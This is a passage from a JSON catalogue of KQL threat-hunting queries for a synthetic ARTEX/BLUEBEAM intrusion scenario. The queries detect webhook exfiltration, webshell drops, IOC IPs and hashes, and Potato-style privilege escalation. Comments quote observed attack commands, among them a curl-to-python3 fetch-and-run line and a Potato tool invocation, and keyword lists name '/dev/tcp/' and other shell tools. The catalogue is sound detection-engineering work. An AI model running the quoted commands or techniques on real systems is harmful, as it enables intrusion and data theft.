    "ProcessRollup2",
    "DnsRequest",
    "file artifacts"
   ],
   "iocTypes": [
    "file name",
    "file path",
    "url",
    "command marker"
   ],
   "query": "// Purpose : ARTEX literal markers and intent-ID file naming across process, file and network telemetry.\n// Derived : Translated from cql/02 (no kql/02 was supplied). Same three regex tiers.\n// Data    : DeviceProcessEvents, DeviceFileEvents, DeviceNetworkEvents (RemoteUrl).\n// Fidelity: Critical for literal markers and named artifacts; High for the intent-ID pattern\n//           (i<digits>_<hex|pth|probe>.<ps1|sql|out|jsp|jspx|txt>).\n// Note    : Regex-heavy. The has_any pre-filters keep it affordable; scope by device group if it is slow.\n// Tuning  : Exclude detection-engineering / intel-notes hosts — these strings live in rule repos too.\nlet LiteralRx = @\"(?i)ntfy\\.sh/artex-|artex[_-]probe|HELLO_FROM_|HELLO1298_TEST_041923|SQLPWN WROTE|Artex-Four-\";\nlet FileRx = @\"(?i)(prod_shell\\.ps1|tmpq794ba1\\.ps1|ebx_chunk1\\.csv|q_tabs\\.sql|(deploy|recon2?)_probe_[0-9a-f]{8,10}\\.zip)\";\nlet IntentRx = @\"(?i)(^|[\\\\/\\s])i\\d{3,5}_([0-9a-f]{6,10}|pth|probe)\\.(ps1|sql|out|jsp|jspx|txt)\\b\";\nlet PreFilter = dynamic([\"artex\",\"HELLO\",\"SQLPWN\",\"prod_shell\",\"tmpq794ba1\",\"ebx_chunk1\",\"q_tabs\",\"_probe_\",\n    \".ps1\",\".sql\",\".out\",\".jsp\",\".txt\"]);\nunion isfuzzy=true\n( DeviceProcessEvents\n  | where Timestamp > ago(30d)\n  | where ProcessCommandLine has_any (PreFilter)\n  | project Timestamp, DeviceName, Src = \"Process\", Artifact = ProcessCommandLine ),\n( DeviceFileEvents\n  | where Timestamp > ago(30d)\n  | where FolderPath has_any (PreFilter)\n  | project Timestamp, DeviceName, Src = \"File\", Artifact = FolderPath ),\n( DeviceNetworkEvents\n  | where Timestamp > ago(30d)\n  | where RemoteUrl has \"artex\"\n  | project Timestamp, DeviceName, Src = \"Network\", Artifact = RemoteUrl )\n| extend Priority = case(\n    Artifact matches regex LiteralRx, \"Critical\",\n    Artifact matches regex FileRx, \"Critical\",\n    Artifact matches regex IntentRx, \"High\",\n    \"\")\n| where isnotempty(Priority)\n| summarize Count = count(), FirstSeen = min(Timestamp), LastSeen = max(Timestamp),\n    Artifacts = make_set(Artifact, 25)\n    by DeviceName, Src, Priority\n| order by Priority asc, LastSeen desc",
   "fileName": "artex/kql/02_campaign_marker_artex.kql",
   "scenario": "artex-markers",
   "sourceGuards": [
    "DeviceFileEvents",
    "DeviceNetworkEvents",
    "DeviceProcessEvents"
   ],
   "anchors": [
    "artex",
    "i3301_381c02c9",
    "q_tabs.sql",
    "HELLO1298"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-kql-03",
   "name": "Scripted Upload to webhook.site / ntfy.sh",
   "language": "KQL",
   "lab": "artex",
   "description": "curl, PowerShell or Python pushing data to webhook.site or ntfy.sh — used to move AD/LDAP dumps and secret material out of the environment. KQL derived from the matching CQL hunt (no KQL was supplied for this use case).",
   "category": "Exfiltration",
   "severity": "high",
   "confidence": "medium",
   "mitre": [
    "TA0010 Exfiltration",
    "T1567.004 Exfiltration Over Web Service: Exfiltration Over Webhook",
    "T1071.001 Application Layer Protocol: Web Protocols"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0010",
     "tactic": "Exfiltration",
     "techniqueId": "T1567.004",
     "subTechniqueId": "T1567.004",
     "technique": "Exfiltration Over Web Service: Exfiltration Over Webhook",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2"
     ]
    },
    {
     "tacticId": "TA0011",
     "tactic": "Command and Control",
     "techniqueId": "T1071.001",
     "subTechniqueId": "T1071.001",
     "technique": "Application Layer Protocol: Web Protocols",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "DeviceNetworkEvents",
      "ProcessRollup2"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "DeviceNetworkEvents",
    "ProcessRollup2"
   ],
   "iocTypes": [
    "url",
    "domain",
    "process",
    "file path"
   ],
   "query": "// Purpose : Scripted egress to webhook.site / ntfy.sh.\n// Derived : Translated from cql/03 (no kql/03 was supplied). Adds a DeviceNetworkEvents branch because\n//           MDE can attribute RemoteUrl to the initiating process, which Falcon DnsRequest cannot.\n// Data    : DeviceProcessEvents (command line), DeviceNetworkEvents (RemoteUrl).\n// Fidelity: Hunting by default; Critical with an artex topic; High with a server-process parent;\n//           Medium when the command line shows an upload (-d / -F / --data / -X POST / Invoke-*).\n// Tuning  : Exclude developer workstations, CI runners and monitoring hosts that use ntfy for alerting.\nlet Dest = dynamic([\"webhook.site\",\"ntfy.sh\"]);\nlet Tools = dynamic([\"curl.exe\",\"curl\",\"powershell.exe\",\"pwsh.exe\",\"pwsh\",\"python.exe\",\"python\",\"python3\",\"wget\"]);\nlet ServerParents = dynamic([\"sqlservr.exe\",\"w3wp.exe\",\"java\",\"java.exe\",\"lsphp\",\"cmd.exe\"]);\nlet UploadRx = @\"(?i)\\s-d\\s|-X\\s+POST|--data|\\s-F\\s|Invoke-(RestMethod|WebRequest)\";\nunion isfuzzy=true\n( DeviceProcessEvents\n  | where Timestamp > ago(30d)\n  | where ProcessCommandLine has_any (Dest)\n  | where FileName in~ (Tools)\n  | project Timestamp, DeviceName, AccountName, Parent = InitiatingProcessFileName, Image = FileName,\n      Evidence = ProcessCommandLine ),\n( DeviceNetworkEvents\n  | where Timestamp > ago(30d)\n  | where RemoteUrl has_any (Dest)\n  | where InitiatingProcessFileName in~ (Tools)\n  | project Timestamp, DeviceName, AccountName = InitiatingProcessAccountName,\n      Parent = InitiatingProcessParentFileName, Image = InitiatingProcessFileName,\n      Evidence = strcat(RemoteUrl, \" | \", InitiatingProcessCommandLine) )\n| extend Priority = case(\n    Evidence has \"artex\", \"Critical\",\n    Parent in~ (ServerParents), \"High\",\n    Evidence matches regex UploadRx, \"Medium\",\n    \"Hunting\")\n| extend Rank = case(Priority == \"Critical\", 1, Priority == \"High\", 2, Priority == \"Medium\", 3, 4)\n| summarize Count = count(), FirstSeen = min(Timestamp), LastSeen = max(Timestamp),\n    Evidence = make_set(Evidence, 20)\n    by DeviceName, AccountName, Parent, Image, Priority, Rank\n| order by Rank asc, LastSeen desc\n| project-away Rank",
   "fileName": "artex/kql/03_exfil_webhook_services.kql",
   "scenario": "artex-exfil",
   "sourceGuards": [
    "DeviceNetworkEvents",
    "DeviceProcessEvents"
   ],
   "anchors": [
    "webhook.site",
    "ntfy.sh",
    "curl",
    "Invoke-RestMethod"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-kql-04",
   "name": "ARTEX / BLUEBEAM IOC Sweep",
   "language": "KQL",
   "lab": "artex",
   "description": "Tiered IP and hash sweep: staging/C2 (high), ARTEX medium tier, hunt-only low tier and shared-VPN ranges, plus reported SHA256/MD5/SHA1 file hashes. KQL derived from the matching CQL hunt (no KQL was supplied for this use case).",
   "category": "Command and Control",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0011 Command and Control",
    "T1105 Ingress Tool Transfer",
    "T1071.001 Application Layer Protocol: Web Protocols"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0011",
     "tactic": "Command and Control",
     "techniqueId": "T1105",
     "subTechniqueId": "",
     "technique": "Ingress Tool Transfer",
     "coverage": "direct",
     "telemetry": [
      "DeviceNetworkEvents",
      "DeviceFileEvents",
      "DeviceProcessEvents",
      "NetworkConnectIP4",
      "ProcessRollup2",
      "file artifacts"
     ]
    },
    {
     "tacticId": "TA0011",
     "tactic": "Command and Control",
     "techniqueId": "T1071.001",
     "subTechniqueId": "T1071.001",
     "technique": "Application Layer Protocol: Web Protocols",
     "coverage": "partial",
     "telemetry": [
      "DeviceNetworkEvents",
      "DeviceFileEvents",
      "DeviceProcessEvents",
      "NetworkConnectIP4",
      "ProcessRollup2",
      "file artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceNetworkEvents",
    "DeviceFileEvents",
    "DeviceProcessEvents",
    "NetworkConnectIP4",
    "ProcessRollup2",
    "file artifacts"
   ],
   "iocTypes": [
    "ipv4",
    "sha256",
    "md5",
    "sha1",
    "url"
   ],
   "query": "// Purpose : IP + hash sweep. Staging/C2 = High; ARTEX medium tier = Medium;\n//           shared-VPN ranges and low-tier IPs are HUNT ONLY (do not block on these).\n// Derived : Translated from cql/04 (no kql/04 was supplied). Same IP tiers and hash lists.\n//           Unlike cql/04, MDE populates SHA1 on file and process events, so the four SHA1-only\n//           indicators (z.aspx, jb.php, cangma.php, cmds.php) are swept here too.\n// Data    : DeviceNetworkEvents, DeviceFileEvents, DeviceProcessEvents.\n// Note    : Hosts behind a reverse proxy or WAF may show the proxy address instead of the client IP —\n//           run kql/08 against edge logs for inbound coverage.\nlet StagingC2 = dynamic([\"103.140.154.152\",\"116.206.125.116\",\"139.84.132.91\",\"139.84.134.148\",\n    \"154.197.141.246\",\"188.253.121.53\",\"188.253.121.93\"]);\nlet ArtexMedium = dynamic([\"123.58.198.236\",\"124.222.109.22\",\"124.223.193.202\",\"134.122.200.96\",\n    \"150.158.102.111\",\"167.160.190.182\",\"167.17.47.213\",\"45.127.35.186\",\"45.152.64.65\",\"45.87.53.6\",\n    \"64.94.85.173\",\"91.224.92.16\",\"91.92.242.3\"]);\nlet ArtexHuntOnly = dynamic([\"101.126.23.9\",\"103.30.78.179\",\"103.42.183.18\",\"107.150.34.18\",\"117.50.196.50\",\n    \"117.72.170.153\",\"122.51.128.105\",\"122.51.155.167\",\"122.51.183.32\",\"122.51.248.170\",\"122.51.44.181\",\n    \"122.51.46.17\",\"124.221.80.161\",\"144.172.85.164\",\"149.104.24.79\",\"149.104.24.91\",\"149.104.29.151\",\n    \"156.238.224.161\",\"162.251.92.25\",\"162.251.94.166\",\"173.249.205.139\",\"192.144.217.101\",\"223.113.41.56\",\n    \"38.147.170.214\",\"47.105.69.187\",\"47.99.67.157\",\"47.99.67.249\",\"49.234.189.73\",\"61.155.145.182\",\"91.229.78.35\"]);\nlet SharedVpn = dynamic([\"141.98.253.0/24\",\"141.98.255.243/32\",\"31.169.53.0/24\",\"194.127.199.96/32\"]);\nlet Sha256s = dynamic([\"001eb437c20805fb94e8e7014c019318f0f3186bc0cd2ea3508245aafbf0c248\",\n    \"052b2461d06b3d3b37f52c3ef308a7c204e01c0b293cce08f6694152f859aa9e\",\n    \"54eee4274db92b85e7148d9581224b47f4badd283103661ae173034ae4eb07fd\",\n    \"57a19c552b14da85f478ab0bc09c9613aaa2425395407b6879c111806c801e9f\",\n    \"68218101d6c83cd34c23c9afc7ca2c7fa13a1bc8138481232a9410c5da4a9386\",\n    \"7bf0cb8dfd5073d3b02668991203f6fdc3ef55c8c730e5edd3274be3d32967bd\",\n    \"89ba544dda435fe58382efe215779e9449e101f7f86a7a978d4820c7e39d5818\",\n    \"cc6e2711d9adbcf54db0edb2e35bd58abe3b1cd7b0aeede4e918736b2c71be80\",\n    \"dd47129298e3f478db2f7a8e7a7b54b448cb3095a91c318554f3eacc42496134\",\n    \"e653a824be01baa02de28fed768d25698ecdaed250ca57790c91fe2f3436c5e1\",\n    \"f800cd76f1989cefb186bf5adabd77446e18afd91ce106c9cea69b70c0ceff13\",\n    \"faf8724f348fc4c4f173a0c2354864b6f3989119ebeed815ca3430217e5707f5\"]);\nlet Md5s = dynamic([\"36cb9b3e7abdc66cf78dabdfbc33c105\",\"16998cbd9b84c2c01283c39b1ec46bb7\",\n    \"3f159d0ac03bc46eaab64019b80c8ada\",\"2adb9db2fd4dd69db2371cfe2cfa88c5\",\"d1df6ac32001f9c5bb339cf209d18732\",\n    \"1f8919d7e2fbff3ec678934d6d633c37\",\"7f7eba684a6b7f50e92514e864407375\",\"1662967f2224d6edda52f162ccdee0f5\",\n    \"06508287e5503294d83db16efb5579ec\",\"472c221c7a03e3d927da66ae0cb35274\",\"bcc90aaf24c6432b13a33510f617807d\",\n    \"5ce0d80f4e910f2c6c3d6d502bd2ecec\",\"7eb0f83edf6e13f72fe4b45a70b37866\",\"d48347b55c5ca9c24b6ceba9f2822f6c\",\n    \"4168aaafde0756e8e0a9b63abb7386bd\"]);\nlet Sha1s = dynamic([\"f0be2b7bdb42cb94d5ba5f90322ddfefcfbf82b7\",\"f3f11be4065f3568e4d41c164689de2c5c904225\",\n    \"6b78683dc20d492daa90e92492e0253f2ef128ff\",\"05868d25cbbb31476c40c0584c01eea5b9352249\"]);\nunion isfuzzy=true\n( DeviceNetworkEvents\n  | where Timestamp > ago(30d)\n  | where RemoteIP in (StagingC2) or RemoteIP in (ArtexMedium) or RemoteIP in (ArtexHuntOnly)\n      or ipv4_is_in_any_range(RemoteIP, SharedVpn)\n  | extend Tier = case(RemoteIP in (StagingC2), \"StagingC2-High\",\n      RemoteIP in (ArtexMedium), \"Artex-Medium\",\n      ipv4_is_in_any_range(RemoteIP, SharedVpn), \"SharedVPN-HuntOnly\",\n      \"Artex-HuntOnly\")\n  | project Timestamp, DeviceName, Indicator = RemoteIP, Tier, Source = \"Network\",\n      Detail = strcat(ActionType, \" \", InitiatingProcessFileName, \" -> \", RemoteIP, \":\", RemotePort) ),\n( union withsource = SrcTable DeviceFileEvents, DeviceProcessEvents\n  | where Timestamp > ago(30d)\n  | where SHA256 in (Sha256s) or MD5 in (Md5s) or SHA1 in (Sha1s)\n  | extend Indicator = case(SHA256 in (Sha256s), SHA256, MD5 in (Md5s), MD5, SHA1)\n  | project Timestamp, DeviceName, Indicator, Tier = \"Hash-High\", Source = SrcTable,\n      Detail = strcat(FolderPath, \" \", FileName) )\n| extend Rank = case(Tier == \"StagingC2-High\", 1, Tier == \"Hash-High\", 2, Tier == \"Artex-Medium\", 3, 4)\n| summarize Hits = count(), FirstSeen = min(Timestamp), LastSeen = max(Timestamp), Details = make_set(Detail, 10)\n    by DeviceName, Indicator, Tier, Source, Rank\n| order by Rank asc, LastSeen desc\n| project-away Rank",
   "fileName": "artex/kql/04_ioc_sweep.kql",
   "scenario": "artex-ioc",
   "sourceGuards": [
    "DeviceFileEvents",
    "DeviceNetworkEvents",
    "DeviceProcessEvents"
   ],
   "anchors": [
    "103.140.154.152",
    "154.197.141.246",
    "45.87.53.6",
    "0b.aspx",
    "001eb437"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-kql-05",
   "name": "Webshell Drop: Log Poisoning & Masqueraded Paths",
   "language": "KQL",
   "lab": "artex",
   "description": "Script files written by DB engines (MySQL general-log poisoning), reported webshell names, and scripts written into gallery/media/upload paths.",
   "category": "Persistence",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0003 Persistence",
    "T1505.003 Server Software Component: Web Shell",
    "T1036.005 Masquerading: Match Legitimate Name or Location"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "direct",
     "telemetry": [
      "DeviceFileEvents",
      "*Written (Falcon)",
      "file artifacts"
     ]
    },
    {
     "tacticId": "TA0005",
     "tactic": "Defense Evasion",
     "techniqueId": "T1036.005",
     "subTechniqueId": "T1036.005",
     "technique": "Masquerading: Match Legitimate Name or Location",
     "coverage": "partial",
     "telemetry": [
      "DeviceFileEvents",
      "*Written (Falcon)",
      "file artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceFileEvents",
    "*Written (Falcon)",
    "file artifacts"
   ],
   "iocTypes": [
    "file path",
    "file name",
    "md5",
    "sha256"
   ],
   "query": "// Purpose : Webshell writes:\n// (1) DB engine writing a script file = query-log poisoning (Weaver OA technique);\n// (2) web process writing scripts into gallery/media/upload paths (masquerading);\n// (3) reported webshell file names.\n// Data : DeviceFileEvents (Windows + Linux).\n// Fidelity: (1) and (3) High; (2) Medium.\n// Tuning : (2) fires on CMS plugin/theme updates. Exclude by InitiatingProcessCommandLine (e.g. wp-cli,\n// package managers) and known change windows.\nlet ScriptExt = dynamic([\".jsp\",\".jspx\",\".aspx\",\".ashx\",\".asmx\",\".php\",\".phtml\"]);\nlet DbProcs = dynamic([\"mysqld\",\"mysqld.exe\",\"mariadbd\",\"mariadbd.exe\",\"sqlservr.exe\"]);\nlet WebProcs = dynamic([\"w3wp.exe\",\"lsphp\",\"php-fpm\",\"php-cgi\",\"java\",\"java.exe\",\"httpd\",\"nginx\",\"certutil.exe\"]);\nlet SuspPaths = dynamic([\"\\\\media\\\\gallery\",\"\\\\images\\\\gallery\",\"/images/gallery\",\"wp-content\\\\ngg\",\"wp-content/ngg\",\n    \"wp-content/uploads\",\"wp-content\\\\uploads\",\"wp-admin/images\",\"wp-admin\\\\images\",\n    \"SIMCardFiles\",\"/app/weaver/ecology\",\"\\\\Windows\\\\Temp\\\\\"]);\nlet KnownNames = dynamic([\"0b.php\",\"0b1.php\",\"0b2.php\",\"jb.php\",\"cangma.php\",\"cangma.aspx\",\"cmds.php\",\"log.php\",\n    \"zhaosa.aspx\",\"zhaosaa.aspx\",\"z.aspx\",\"0b.aspx\",\"0b1.aspx\",\"rgmsr.aspx\",\"cmdss.aspx\",\n    \"gallery_261_Pic.aspx\",\"gallery_262_Pic.aspx\",\"f1169f.jsp\",\"h1278.jsp\",\"q601084.jsp\",\n    \"k1278y2.jsp\",\"i1279_808615.jsp\",\"noticed814.jspx\"]);\nDeviceFileEvents\n| where Timestamp > ago(30d)\n| where ActionType in (\"FileCreated\",\"FileModified\",\"FileRenamed\")\n| extend Ext = tolower(strcat(\".\", tostring(split(FileName, \".\")[-1])))\n| where Ext in (ScriptExt)\n| extend Signal = case(\n    InitiatingProcessFileName in~ (DbProcs), \"DB engine wrote script (log poisoning)\",\n    FileName in~ (KnownNames), \"Reported webshell name\",\n    InitiatingProcessFileName in~ (WebProcs) and FolderPath has_any (SuspPaths), \"Web proc wrote script to media/upload path\",\n    \"\")\n| where isnotempty(Signal)\n| extend Priority = iff(Signal startswith \"DB engine\" or Signal startswith \"Reported\", \"High\", \"Medium\")\n| summarize FirstSeen = min(Timestamp), LastSeen = max(Timestamp),\n    Files = make_set(FolderPath, 50), Hashes = make_set(SHA256, 50)\n    by DeviceName, InitiatingProcessFileName, InitiatingProcessAccountName, Signal, Priority\n| order by Priority asc, LastSeen desc",
   "fileName": "artex/kql/05_persistence_webshell_file_drop.kql",
   "scenario": "artex-webshell-drop",
   "sourceGuards": [
    "DeviceFileEvents"
   ],
   "anchors": [
    "mysqld",
    "i1279_808615.jsp",
    "gallery_261_Pic.aspx",
    "rgmsr.aspx"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-kql-06",
   "name": "BLUEBEAM Hex-Boundary Command Wrapper",
   "language": "KQL",
   "lab": "artex",
   "description": "The BLUEBEAM webshell client brackets every command with random hex echoes plus cd (Windows) or pwd (Linux) so it can parse output boundaries.",
   "category": "Execution",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0003 Persistence",
    "T1505.003 Server Software Component: Web Shell",
    "T1059.003 Command and Scripting Interpreter: Windows Command Shell",
    "T1059.004 Command and Scripting Interpreter: Unix Shell"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "memory / shell-history artifacts"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.003",
     "subTechniqueId": "T1059.003",
     "technique": "Command and Scripting Interpreter: Windows Command Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "memory / shell-history artifacts"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.004",
     "subTechniqueId": "T1059.004",
     "technique": "Command and Scripting Interpreter: Unix Shell",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2",
      "memory / shell-history artifacts"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "ProcessRollup2",
    "memory / shell-history artifacts"
   ],
   "iocTypes": [
    "command marker",
    "process",
    "user"
   ],
   "query": "// Purpose : BLUEBEAM webshell client command wrapper. Every command is bracketed by random hex echoes.\n// Windows: cmd /c cd /d \"<PATH>\" & <CMD> & echo <HEX1> & cd & echo <HEX2>\n// Linux : sh -c /bin/sh -c \"cd \"<PATH>\";<CMD>;echo <HEX1>;pwd;echo <HEX2>\"\n// Why : Reported as an operational signature of the BLUEBEAM client across Windows and Linux.\n// Observed tokens are 8–12 hex chars; the regex allows 4–16 for variance.\n// Data : DeviceProcessEvents.\n// Fidelity: High. Other webshell managers use similar wrappers — still malicious context.\nlet WinRx = @\"(?i)cd\\s+/d\\s+\"\"?[^&]+\"\"?\\s*&.+&\\s*echo\\s+[0-9a-f]{4,16}\\s*&\\s*cd\\s*&\\s*echo\\s+[0-9a-f]{4,16}\";\nlet LinRx = @\"(?i)cd\\s+\"\"[^\"\"]+\"\";.+;\\s*echo\\s+[0-9a-f]{4,16};\\s*pwd;\\s*echo\\s+[0-9a-f]{4,16}\";\nDeviceProcessEvents\n| where Timestamp > ago(90d)\n| where ProcessCommandLine matches regex WinRx or ProcessCommandLine matches regex LinRx\n| extend Platform = iff(ProcessCommandLine matches regex WinRx, \"Windows\", \"Linux\")\n| extend InnerCmd = extract(@\"(?i)(?:\"\"\\s*&|\"\";)\\s*(.+?)\\s*[;&]\\s*echo\\s+[0-9a-f]{4,16}\", 1, ProcessCommandLine)\n| extend Priority = iff(ProcessCommandLine has_any (\"/dev/tcp/\",\"copy_fail\",\"urlcache\",\"potato\",\"whoami\",\"net user\"),\n    \"Critical\", \"High\")\n| summarize FirstSeen = min(Timestamp), LastSeen = max(Timestamp), Count = count(),\n    InnerCmds = make_set(InnerCmd, 50)\n    by DeviceName, AccountName, InitiatingProcessFileName, Platform, Priority\n| order by Priority asc, LastSeen desc",
   "fileName": "artex/kql/06_campaign_marker_cmd_wrapper.kql",
   "scenario": "artex-wrapper",
   "sourceGuards": [
    "DeviceProcessEvents"
   ],
   "anchors": [
    "echo 5522ec0c9b6c",
    "pwd",
    "cd /d"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-kql-07",
   "name": "Potato Family & CVE-2026-31431 PoC Escalation",
   "language": "KQL",
   "lab": "artex",
   "description": "Potato-family SeImpersonate abuse (JayPotato-style start.exe, PrintSpoofer renamed msp.out, McpManagementPotato) and the CVE-2026-31431 PoC piped from curl into python3.",
   "category": "Privilege Escalation",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0004 Privilege Escalation",
    "T1134.001 Access Token Manipulation: Token Impersonation/Theft",
    "T1068 Exploitation for Privilege Escalation",
    "T1059.006 Command and Scripting Interpreter: Python"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0004",
     "tactic": "Privilege Escalation",
     "techniqueId": "T1134.001",
     "subTechniqueId": "T1134.001",
     "technique": "Access Token Manipulation: Token Impersonation/Theft",
     "coverage": "direct",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2"
     ]
    },
    {
     "tacticId": "TA0004",
     "tactic": "Privilege Escalation",
     "techniqueId": "T1068",
     "subTechniqueId": "",
     "technique": "Exploitation for Privilege Escalation",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.006",
     "subTechniqueId": "T1059.006",
     "technique": "Command and Scripting Interpreter: Python",
     "coverage": "partial",
     "telemetry": [
      "DeviceProcessEvents",
      "ProcessRollup2"
     ]
    }
   ],
   "dataSources": [
    "DeviceProcessEvents",
    "ProcessRollup2"
   ],
   "iocTypes": [
    "file path",
    "process",
    "command marker"
   ],
   "query": "// Purpose : Privilege escalation tradecraft seen after webshell access.\n// Windows: Potato family abusing SeImpersonatePrivilege.\n// Linux : CVE-2026-31431 PoC fetched with curl and piped into python3 (fileless).\n// Why : Observed: \"start.exe -t * -p cmd.exe -l 1337 -a ...\" (JayPotato), PrintSpoofer renamed \"msp.out\",\n// McpManagementPotato.exe run from C:\\ProgramData\\, \"curl ... copy_fail_exp.py | python3\".\n// Data : DeviceProcessEvents.\n// Fidelity: Named artifacts High/Critical. Pipe-to-python Medium. Service account -> SYSTEM shell Medium\n// (built from described technique, not a sample).\n// Tuning : Exclude red-team hosts. For pipe-to-python, allow-list known installer URLs.\nlet PotatoRx = @\"(?i)\\s-t\\s+\\*\\s+-p\\s+\\S+.*\\s-l\\s+\\d+\";\nlet SvcAcct = @\"(?i)^(iis apppool\\\\|nt service\\\\mssql|mssql|network service|local service)\";\nunion isfuzzy=true\n( DeviceProcessEvents\n  | where ProcessCommandLine matches regex PotatoRx\n      or FileName in~ (\"McpManagementPotato.exe\",\"msp.out\")\n      or ProcessCommandLine has_any (\"McpManagementPotato\",\"msp.out\",\"GodPotato\",\"PrintSpoofer\")\n      or (FolderPath has @\"\\ProgramData\\\" and FileName in~ (\"by.exe\",\"start.exe\"))\n  | extend Signal = \"Potato tool artifact\", Priority = \"High\" ),\n( DeviceProcessEvents\n  | where ProcessCommandLine has \"copy_fail\"\n      or (ProcessCommandLine has_any (\"curl\",\"wget\") and ProcessCommandLine matches regex @\"\\|\\s*python3?\\b\"\n      and InitiatingProcessFileName in~ (\"sh\",\"bash\",\"lsphp\",\"php-fpm\"))\n  | extend Signal = \"Remote script piped to python (CVE-2026-31431 PoC pattern)\",\n      Priority = iff(ProcessCommandLine has \"copy_fail\", \"Critical\", \"Medium\") ),\n( DeviceProcessEvents\n  | where AccountSid == \"S-1-5-18\"\n  | extend ParentAcct = strcat(InitiatingProcessAccountDomain, \"\\\\\", InitiatingProcessAccountName)\n  | where ParentAcct matches regex SvcAcct\n  | where FileName in~ (\"cmd.exe\",\"powershell.exe\",\"whoami.exe\",\"net.exe\",\"net1.exe\")\n  | extend Signal = \"Service account parent -> SYSTEM shell (token impersonation)\", Priority = \"Medium\" )\n| summarize FirstSeen = min(Timestamp), LastSeen = max(Timestamp), Cmds = make_set(ProcessCommandLine, 25)\n    by DeviceName, AccountName, InitiatingProcessFileName, FileName, Signal, Priority\n| order by Priority asc, LastSeen desc",
   "fileName": "artex/kql/07_privesc_potato_copyfail.kql",
   "scenario": "artex-privesc",
   "sourceGuards": [
    "DeviceProcessEvents"
   ],
   "anchors": [
    "-t * -p cmd.exe",
    "copy_fail",
    "ProgramData",
    "SYSTEM"
   ],
   "simulationNote": "Deterministic synthetic ARTEX/BLUEBEAM telemetry only. Reported indicators appear inside synthetic events; no tenant, file, or provider is queried.",
   "author": "Dhruv Singh",
   "dateAdded": "2026-11-06",
   "lastUpdated": "2026-12-04"
  },
  {
   "id": "artex-kql-08",
   "name": "Edge / WAF: Webshell Params, Weaver & Kudu Abuse",
   "language": "KQL",
   "lab": "artex",
   "description": "Server-side and WAF signals: JSP webshell parameter schemes, NTLM relay through a webshell, Weaver OA checkVsql and checkLogin abuse, ARTEX probes, and scripted Kudu command/VFS use.",
   "category": "Initial Access",
   "severity": "critical",
   "confidence": "high",
   "mitre": [
    "TA0001 Initial Access",
    "T1190 Exploit Public-Facing Application",
    "T1505.003 Server Software Component: Web Shell",
    "T1110.003 Brute Force: Password Spraying",
    "T1059.009 Command and Scripting Interpreter: Cloud API"
   ],
   "attackMappings": [
    {
     "tacticId": "TA0001",
     "tactic": "Initial Access",
     "techniqueId": "T1190",
     "subTechniqueId": "",
     "technique": "Exploit Public-Facing Application",
     "coverage": "direct",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0003",
     "tactic": "Persistence",
     "techniqueId": "T1505.003",
     "subTechniqueId": "T1505.003",
     "technique": "Server Software Component: Web Shell",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0006",
     "tactic": "Credential Access",
     "techniqueId": "T1110.003",
     "subTechniqueId": "T1110.003",
     "technique": "Brute Force: Password Spraying",
     "coverage": "partial",
     "telemetry": [
      "W3CIISLog",
      "AppServiceHTTPLogs",
      "CommonSecurityLog",
      "webserver logs"
     ]
    },
    {
     "tacticId": "TA0002",
     "tactic": "Execution",
     "techniqueId": "T1059.009",
     "subTechniqueId": "T1059.009",
